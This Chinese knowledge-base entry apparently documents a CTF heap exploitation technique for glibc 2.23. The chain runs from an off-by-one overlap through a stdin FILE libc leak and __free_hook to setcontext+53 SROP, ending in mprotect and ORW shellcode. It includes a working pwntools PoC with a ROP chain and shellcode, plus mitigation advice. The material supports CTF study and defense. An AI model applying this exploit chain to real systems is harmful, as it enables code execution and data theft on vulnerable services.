---
id: binary-pwn-heap-offbyone-no-show-stdin-fsop-freehook-setcontext-srop-orw
title: 无 show 的 off-by-one 堆题：fastbin 重叠 + stdin FILE(0xfbad2887) 泄露 libc，fastbin 打 __free_hook 接 setcontext+53 SROP，mprotect 后 jmp rsp 执行 ORW shellcode
type: scenario
domain: binary
path: binary/pwn/heap
technique: offbyone-no-show-stdin-fsop-freehook-setcontext-srop-orw
tags:
- pwn
- heap
- off-by-one
- fastbin
- no-show
- fsop
- stdin
- free-hook
- setcontext
- srop
- mprotect
- orw
- glibc-2.23
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1247
  verified_at: '2026-12-14T12:09:12+08:00'
  notes: 已对照原文核对：无 show 的 off-by-one（逐字节 read + 末尾补 0）、checksec（Full RELRO/Canary/NX/PIE）、exp 中 fastbin 重叠、0x25dd 部分覆写 stdin(_flags=0xfbad2887|0x1000) 泄露、__free_hook→setcontext+53 + SigreturnFrame、mprotect(0x2000,7)→jmp rsp→ORW 均与原文 exp 一致；原文未解释 stdin 泄露的 glibc 内部机制、exp 无运行结果，未实机复跑；标题/别名/正文未含赛事与题目名。
url: /docs/binary/pwn/heap/binary-pwn-heap-offbyone-no-show-stdin-fsop-freehook-setcontext-srop-orw/
draft: false
kb_aliases:
- SROP 引伸
- setcontext+53 SROP
- stdin 0xfbad2887 泄露
- 无 show stdin FILE 泄露
- fastbin 打 __free_hook setcontext
- SigreturnFrame mprotect ORW
---

## 一句话结论

在无 show 的 off-by-one 堆题（glibc 2.23、Full RELRO/Canary/PIE）中，先用 off-by-one 改相邻块 size 制造 fastbin/unsorted 重叠，并部分覆写 fastbin fd（低 2 字节，1/16 爆破）把分配落到 `_IO_2_1_stdin_` 前 0x33 字节，写入 `_flags=0xfbad2887|0x1000` 并清零读指针取得 libc 泄露；再用 fastbin attack 把 `__free_hook` 改成 `setcontext+53`，用 SigreturnFrame 布置寄存器，经 syscall 执行 `mprotect` 后 `jmp rsp` 运行 ORW shellcode 读取 flag。

## 原理

- 程序只有 add/delete/edit、没有 show；输入函数按 size 循环 `read(0,&buf,1)` 并在末尾补 0，存在 off-by-one，可改写下一个堆块的 size（示例改成 0xf1、0xa1），配合 free 让 unsorted 块与 fastbin 块重叠。
- **无 show 的 libc 泄露（stdin FILE）**：再次 fastbin dup 后把 fastbin fd 的低 2 字节部分覆写为 `0x25dd`（目标 `_IO_2_1_stdin_ - 0x33`；bit12 受 ASLR 影响，约 1/16 需爆破）。取到该伪块后写入 `'c'*0x33 + p64(0xfbad2887|0x1000) + p64(0)*3`，即覆盖 stdin 的 `_flags` 与 `_IO_read_ptr/_read_end/_read_base`；随后从进程读取，0x88 字节后的 8 字节即 `_IO_2_1_stdin_` 地址，减去符号得 libc 基址。原文未展开该泄露的 glibc 内部机制，exp 按此使用（可对照 stdout 0xfbad1800 泄露同族思路理解）。
- **SROP 收尾**：再次 fastbin attack 把分配目标指到 `__free_hook` 附近（`-0x20`/`-0x13`）；用 pwntools `SigreturnFrame` 构造 frame：`rdi=0`、`rsi=(free_hook)&~0xfff`、`rdx=0x2000`、`rsp=同一页`、`rip=syscall;ret`，把 frame 数据写进块；再把 `setcontext+53` 写到 `__free_hook` 位置。delete 触发 `__free_hook`，此时 rdi 指向含 frame 的块；`setcontext+53` 从 `[rdi+0xa0]` 恢复 rsp 等寄存器并 ret 到 `frame.rip`（从 +53 进入可跳过 `fldenv`，避免崩溃）。
- **mprotect + jmp rsp**：frame.rip 处的 `syscall;ret` 配合后续 ROP（`pop rdi/rsi/rdx/rax; syscall`）执行 `mprotect(page,0x2000,7)`，再 `jmp rsp` 跳到随后发送的 shellcode。
- **ORW**：shellcode 用 open("flag")/read/write(1,...) 输出 flag 后 exit，不依赖 execve，适用于 seccomp 或直接读 flag 的题目。
- 该链条的每一段（off-by-one 改 size、fastbin dup、FILE 泄露、free_hook 劫持）都是经典原语，组合的关键是：没有 show 时先解决 libc 泄露，再选一个可控 rdi 的函数指针（`__free_hook`）把控制流交给 setcontext。

## 触发条件

- glibc 2.23（存在 `__free_hook`，setcontext 偏移与 exp 一致；原文使用 libc-2.23）。
- 存在 off-by-one（或多一字节写）可改相邻堆块 size；delete 不置空/可 UAF，edit 可写已释放块，用于 fastbin dup。
- 无 show 或 show 无法泄露 libc；能接受 1/16 量级的爆破重试。
- 目标 libc 已知（`_IO_2_1_stdin_`、`__free_hook`、setcontext 与 syscall/jmp rsp gadget 偏移）。

## 利用步骤

1. 堆风水：add 若干 0x68/0x78 块，用 off-by-one 把相邻块 size 改成 0xf1/0xa1，free 组合制造 unsorted 与 fastbin 重叠。
2. 分配 0x98 块并 edit 改 size=0x71、fd 低 2 字节为 0x25dd（1/16 爆破）指向 `_IO_2_1_stdin_ - 0x33`。
3. add 取到伪块，写入 `'c'*0x33 + p64(0xfbad2887|0x1000) + p64(0)*3`；recv 0x88 后取 8 字节减 `_IO_2_1_stdin_` 得 libc 基址。
4. 再次 fastbin attack 把链指向 `__free_hook-0x20`/`-0x13`，分配重叠块。
5. 构造 `SigreturnFrame` 并写入块；把 `setcontext+53` 写入 `__free_hook`；delete 触发。
6. 发送 `flat(layout)+shellcode`：mprotect(page,0x2000,7) → jmp rsp → ORW 输出 flag。

## PoC

```python
from pwn import *
context.arch = 'amd64'
libc = ELF('./x64_libc-2.23.so.6')

# 关键片段（摘自原文 exp，偏移与目标 libc 绑定，未复跑）
frame = SigreturnFrame()
frame.rdi = 0
frame.rsi = (libc_addr + libc.symbols['__free_hook']) & 0xfffffffffffff000
frame.rdx = 0x2000
frame.rsp = (libc_addr + libc.symbols['__free_hook']) & 0xfffffffffffff000
frame.rip = libc_addr + 0xbc375            # syscall; ret
payload = str(frame)

add(0x68, payload[0x80:0x80+0x60] + '\n')
add(0x68, 'fff' + p64(libc_addr + libc.symbols['setcontext'] + 53) + '\n')
edit(1, payload[:0x98])
delete(1)                                  # 触发 __free_hook -> setcontext+53

layout = [
    libc_addr + 0x21102,   # pop rdi; ret
    (libc_addr + libc.symbols['__free_hook']) & 0xfffffffffffff000,
    libc_addr + 0x202e8,   # pop rsi; ret
    0x2000,
    libc_addr + 0x1b92,    # pop rdx; ret
    7,
    libc_addr + 0x33544,   # pop rax; ret
    10,                    # mprotect
    libc_addr + 0xbc375,   # syscall; ret
    libc_addr + 0x2a71,    # jmp rsp
]
shellcode = asm('''
sub rsp, 0x800
push 0x67616c66
mov rdi, rsp
xor esi, esi
mov eax, 2
syscall
mov edi, eax
mov rsi, rsp
mov edx, 0x100
xor eax, eax
syscall
mov edx, eax
mov rsi, rsp
mov edi, 1
mov eax, edi
syscall
xor edi, edi
mov eax, 231
syscall
''')
p.send(flat(layout) + shellcode)
```

## 变体与关联

- 有 show 但只泄代码段、用 stdout `0xfbad1800` 泄 libc 的同族链见 [[binary-pwn-heap-offbyone-show-codebase-stdout-leak-freehook-mprotect-orw]]。
- 无 show、走 stdout-0x43 部分覆写 + `__malloc_hook` one_gadget 的路线见 [[binary-pwn-heap-no-show-fastbin-unsorted-overlap-stdout-bruteforce-malloc-hook]]。
- `__free_hook` 接 `setcontext+61` + bridge gadget 的版本见 [[binary-pwn-heap-freehook-setcontext61-bridge-orw]]。
- 变体：stdin 泄露目标也可换成 stdout 系列；最终执行可换 one_gadget（若不禁 execve）；`setcontext+53` 可换成其它 ucontext 恢复入口。
- 边界：exp 中 `0x25dd`、各 gadget 与 libc 偏移均与具体 libc 绑定；stdin 泄露的 glibc 内部机制原文未解释，换 libc/glibc 版本需重新验证。

## 检测与防御

- 修复根因：输入函数严格限制写入长度为 size（不写 size+1 字节、不额外补 0 越界）；delete 后指针置空；edit 校验块状态。
- 加固：升级 glibc（移除 hooks）；开启 tcache key/safe-linking；Full RELRO/PIE/Canary 已有，但本链不依赖 GOT 写，仍需堆元数据与 FILE 完整性检查。
- 检测：fastbin fd 指向 libc 数据段（stdin/stdout 附近）；`_IO_2_1_stdin_._flags` 变为 0xfbad2887/0xfbad3887 或读指针被清零；`__free_hook` 出现 setcontext 地址。
